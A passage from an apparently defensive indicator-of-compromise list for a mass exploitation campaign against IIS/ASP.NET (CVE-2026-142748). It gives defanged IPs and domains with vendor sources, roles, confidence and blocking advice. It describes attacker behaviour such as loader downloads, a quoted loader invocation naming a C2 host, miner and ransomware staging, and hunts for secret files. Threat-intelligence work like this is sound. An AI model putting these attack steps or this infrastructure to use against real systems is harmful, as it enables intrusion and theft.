- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry): staging server that `certutil.exe` started under `w3wp.exe` tried to download executables from, for execution from `C:\Windows\Temp` (blocked by an endpoint policy on servers Field Effect monitors); Field Effect later retrieved `cve.exe` from it and advises blocking it. Hosting not stated.

### `45.3.54[.]103`

type: ipv4 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: exploit_source; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry; one small-business domain controller that also published RD Web Access): sent the first exploit request, a test that returned the server's name; four more addresses (not listed) ran the same test over the next five hours, which the endpoint did not see because the test starts no process. A check only, with no payload reported (our reading). Hosting not stated.; first seen 2026-12-09T18:59Z

### `45.39.198[.]18`

type: ipv4 · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress (victim telemetry): source host of the PowerShell loader `install.ps1`, whose C2 hostname is c05[.]45-39-198-18[.]sslip[.]io. Listed twice in the IOC CSV. Hosting not stated.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "installer and pool", given for 45.39.198[.]18, 198.200.58[.]21 and c05[.]45-39-198-18[.]sslip[.]io together): the c05 operator (Acronis clustering confidence: high; ours: medium) fetched `install.ps1` from here and later from 198.200.58[.]21, calling it with `c05 c05[.]45-39-198-18[.]sslip[.]io 443 <victim-ip>_443`; it deploys XMRig into a hidden `C:\ProgramData\.k-<victim-ip>_443` folder and redeploys it every few minutes after quarantine. Hosting not stated.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): source of the PowerShell loader `install.ps1`. Hosting not stated.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given). Huntress reports it as the source of the `install.ps1` loader; Sophos also lists `install.ps1` on ports 80 and 8081, `persist.ps1` and the bare host (bulk list). Our reading: payload host. Hosting not stated.

### `45.86.68[.]64`

type: ipv4 · clusters: [C-15](clusters/C-15-1ps1-python-loader.md) (medium)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry): host of `1.ps1`, which an encoded PowerShell command wrapped in the `NEMESIIS-END` output format tried to download and run in memory at multiple organisations within minutes on 2026-12-10; Field Effect advises blocking it. Hosting not stated.; first seen 2026-12-10
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11, not in the report): source of `1.ps1` (SHA-256 802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9). Vantage not stated; hosting not stated.

### `46.30.188[.]173`

type: ipv4 · ⚠ Do not block

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "found in" `sspicli.dll` (`b904104a…`). Sophos gives no role; our reading: a C2 address in the sample. Not listed as C2, so not blockable on this listing alone. Hosting not stated.

### `5.189.159[.]37`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `5.253.57[.]10`

type: ipv4 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: exploit_source; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry; one small-business domain controller that also published RD Web Access): a third operator "attempted" to retrieve the server's ASP.NET `validationKey` and `decryptionKey` through .NET reflection, repeating the request; the HTTP responses of 509 and 537 bytes were "consistent with" attempted machine-key collection, and no process execution was recorded. An attempt with no payload or completed chain reported, so not marked for blocking, like the other addresses on this server (our reading). Hosting not stated.; first seen 2026-12-10T07:37Z; last seen 2026-12-10T08:23Z

### `64.225.113[.]131`

type: ipv4 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): exploit source of 2 runs of the same loader kit against IIS sensors on 2026-12-12 (10:09 and 11:43 UTC), each pointing at hxxp://143.198.171[.]155/hello.png. Lupovis: a DigitalOcean droplet in the US with only ports 22 and 80 open and the stock Apache2 Ubuntu page on port 80.; first seen 2026-12-12T10:09Z; last seen 2026-12-12T11:43Z

### `64.227.29[.]56`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Added on 2026-12-11.

### `64.227.72[.]63`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `65.111.26[.]133`

type: ipv4 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: exploit_source; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry; one small-business domain controller that also published RD Web Access): one of the addresses that ran the server-name test; it tried six shell commands, all of which failed. No payload reported (our reading). Hosting not stated.; first seen 2026-12-09T22:27Z; last seen 2026-12-09T22:27Z

### `67.220.7[.]79`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence low; Rapid7 IOC list, under "Threat actor source IP addresses", from 2026-12-09 (vantage not stated). On 2026-12-11 Rapid7 corrected the entry to 67.220.72[.]79. Hosting not stated.; WITHDRAWN 2026-12-11: corrected to 67.220.72[.]79; CONFLICT: Sophos still lists this address (IOC CSV, 2026-12-11), very likely copied from Rapid7's uncorrected list (our reading); SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; CONFLICT: Rapid7 withdrew this address on 2026-12-11 as a typo for 67.220.72[.]79; Sophos still lists it, very likely copied from Rapid7's uncorrected list (our reading); SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `67.220.72[.]79`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Rapid7 added it on 2026-12-11 as a correction of 67.220.7[.]79.

### `67.220.73[.]34`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `67.220.85[.]202`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `68.164.5[.]119`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `68.168.29[.]21`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `68.168.29[.]23`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `68.183.1[.]199`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `79.133.42[.]141`

type: ipv4 · ⚠ Do not block

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: exploit_source; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry; one small-business domain controller that also published RD Web Access): a second operator, working while WinWatchdog was on the server, interleaved its own `whoami` commands, reading each 28-byte result file back through a separate exploit request. Commands only, no payload reported (our reading). Hosting not stated.; first seen 2026-12-10T03:34Z; last seen 2026-12-10T04:44Z

### `85.155.14[.]17`

type: ipv4

- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: code execution and a hunt for secrets (`web.config`, `.env`, `secrets.json`, `set`) from this address at 00:47 UTC on 2026-12-12, before the Sorry attack; Lupovis does not tie it to the Sorry run and never saw the address itself. Hosting not stated; SolidCore Hosting LTD address space per our lookup (RIPE RDAP, 2026-12-14).; first seen 2026-12-12T00:47Z

### `85.155.15[.]137`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `91.213.189[.]7`

type: ipv4 · clusters: [C-17](clusters/C-17-nms-japan-sweep-operator.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-japan-operator-934-servers-three-confirmed); first reported 2026-12-17; report date 2026-12-17; roles: exploit_source, payload_host, c2; first-hand, confidence medium; Lupovis (the operator's own server data: tool logs, saved requests and the indicator list; Lupovis does not say how it obtained it): the one server, called "vps4" in the tools, that ran the operator's NemesIIS scanning, exploit requests, callbacks, payload staging and storage against 937 target addresses (864 in Japan, 52 in Indonesia), from the first round at 2026-12-10T15:42Z to the last watchdog at 2026-12-15T18:32Z. Lupovis gives AS967 VMISS Inc., registered in Hong Kong. Our lookup (RDAP, 2026-12-19): 91.213.189[.]0/24, `US-HXKVM-20191108`, registrant Hostker LLC, HK. A rented VPS.; first seen 2026-12-10T15:42Z; last seen 2026-12-15T18:32Z

### `91.224.92[.]155`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Added on 2026-12-11.

## domain

### `179[.]43[.]175[.]22[.]nip[.]io`

type: domain · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry, Variant E, one server): download host of a PowerShell script that `cmd.exe` ran under `w3wp.exe`. A nip[.]io wildcard-DNS name that resolves to the address in its label, 179.43.175[.]22 (our note): block the full hostname, not `nip[.]io`.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10) (no note; typed `url` without a scheme): download host of Field Effect's Variant E (one server). A nip[.]io wildcard-DNS name that resolves to 179.43.175[.]22 (our note): block the full hostname, not `nip[.]io`.
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays Blackpoint Cyber (Update 10 and IOC table): FleetAgent V8 command and control over WebSocket at `wss://179.43.175[.]22[.]nip[.]io/agent` (a `wss` URL, recorded here as its host).

### `888317[.]xyz`

type: domain · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; first-hand, confidence high; Field Effect (sample analysis): TDGate command-and-control domain, port 443, in the configuration block of `nw.exe`.
- [Field Effect (via Blackpoint Cyber)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect credits Blackpoint Cyber with reporting this domain as TDGate's command-and-control server (IOC table; vantage not stated); Field Effect also found it in `nw.exe`.

### `c05[.]118-193-77-16[.]sslip[.]io`

type: domain · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: mining_pool; first-hand, confidence medium; Field Effect (victim telemetry and script analysis; Update 11): pool host on port 443 in the miner configuration staged by `install.ps1`; an sslip.io wildcard DNS name that resolves to 118.193.77[.]16 by construction (our note). Field Effect says the `c05` prefix and wildcard DNS match Acronis's c05 mining cluster, which used the same loader file name on different infrastructure.

### `c05[.]45-39-198-18[.]sslip[.]io`

type: domain · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (medium)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress (victim telemetry): C2 hostname of the `install.ps1` loader. An sslip[.]io wildcard-DNS name that resolves to the address in its label, 45.39.198[.]18 (our note): block the full hostname, not `sslip[.]io`.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: mining_pool; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "installer and pool", given for 45.39.198[.]18, 198.200.58[.]21 and c05[.]45-39-198-18[.]sslip[.]io together): host passed to `install.ps1` with port 443 by the c05 operator (Acronis clustering confidence: high; ours: medium); we read it as the XMRig pool (our reading). An sslip[.]io wildcard-DNS name for 45.39.198[.]18 (our note): block the full hostname, not `sslip[.]io`.
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; relayed, confidence medium; Field Effect relays unnamed researchers (Update 4 and IOC table; vantage not stated) in wording that matches Huntress's report (our reading): C2 of the `install.ps1` loader. An sslip[.]io wildcard-DNS name (our note): block the full hostname.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)

### `d[.]yuetu[.]xin`

type: domain

- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: other; relayed, confidence medium; Lupovis lists it among the indicators of researcher r3nzsec's Exchange trap case and never saw it itself; Lupovis gives no role (hence `other`), activity or date: attacker-run infrastructure in that case is our reading, which is why it is `safe_to_block` yes.

### `einsteineducationecosystem[.]com`

type: domain

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "found in" `sspicli.dll` (`b904104a…`). Sophos gives no role; our reading: a C2 domain in the sample. Whether it is attacker-registered or a compromised site is not stated.

### `filebin[.]net`

type: domain · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence low; Field Effect (victim telemetry): public file-sharing service that hosted the `nemesiis2026` scripts; Field Effect advises alerting on unexpected requests from IIS servers to it. A shared platform, so generic; part of the C-14 activity, left untagged.

### `ftp[.]jiancai008[.]com`

type: domain · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): listed with the worm's distribution infrastructure; no path or protocol given.

### `fusioneconomynow[.]com`

type: domain

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11) (vantage not stated): "found in" `sspicli.dll` (`b904104a…`). Sophos gives no role; our reading: a C2 domain in the sample. Whether it is attacker-registered or a compromised site is not stated.

### `google[.]com`

type: domain · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-12; report date 2026-12-12; roles: spoofed_host; first-hand, confidence low; Huntress (sample analysis): Host header value the encryptor's beacon forges in its raw HTTP request to 198.211.104[.]54. A legitimate parent platform: never block it. Part of the C-01 Sorry activity, left untagged because it is generic.; first seen 2026-12-12

### `greedycat[.]oss-cn-hongkong[.]aliyuncs[.]com`

type: domain

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host; first-hand, confidence high; Acronis (endpoint telemetry; long tail of smaller operators; no date or host count); IOC table "WDSEnum side-load host": Alibaba Cloud storage bucket a `WDSEnum.exe` / `WDSCLIENTAPI.dll` side-load was fetched from. A different bucket from C-04's. An attacker-chosen bucket on a shared platform: block the full hostname, not `aliyuncs[.]com`.

### `gulf[.]moneroocean[.]stream`

type: domain · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: mining_pool; first-hand, confidence low; Field Effect (sample analysis): MoneroOcean mining pool address, port 443, embedded in `nw.exe`. A public pool, not attacker infrastructure; part of the C-05 activity, left untagged because it is generic.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: mining_pool; first-hand, confidence low; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): MoneroOcean mining pool. A public pool, not attacker infrastructure; Field Effect found it in the C-05 payload, left untagged because it is generic.

### `i[.]jiancai008[.]com`

type: domain · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): worm distribution host serving `/sys/iis.exe` (Field Effect gives the URL without a scheme).

### `i[.]zhzy999[.]net`

type: domain · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): worm distribution host serving `/sys/iis.exe` (Field Effect gives the URL without a scheme).

### `kaquanhao[.]oss-cn-hongkong[.]aliyuncs[.]com`

type: domain · clusters: [C-04](clusters/C-04-nukerat-oss-bucket.md) (medium)

